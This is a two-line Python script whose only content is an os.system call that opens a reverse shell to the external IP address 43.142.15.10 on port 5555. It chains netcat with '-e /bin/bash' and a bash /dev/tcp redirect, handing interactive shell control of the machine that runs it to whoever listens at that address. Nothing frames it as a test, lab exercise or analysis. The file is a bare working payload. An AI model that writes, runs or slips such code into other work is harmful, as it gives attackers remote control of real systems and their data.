import os
os.system("nc 43.142.15.10 5555 -e /bin/bash | /bin/bash -i >& /dev/tcp/43.142.15.10/5555 0>&1;")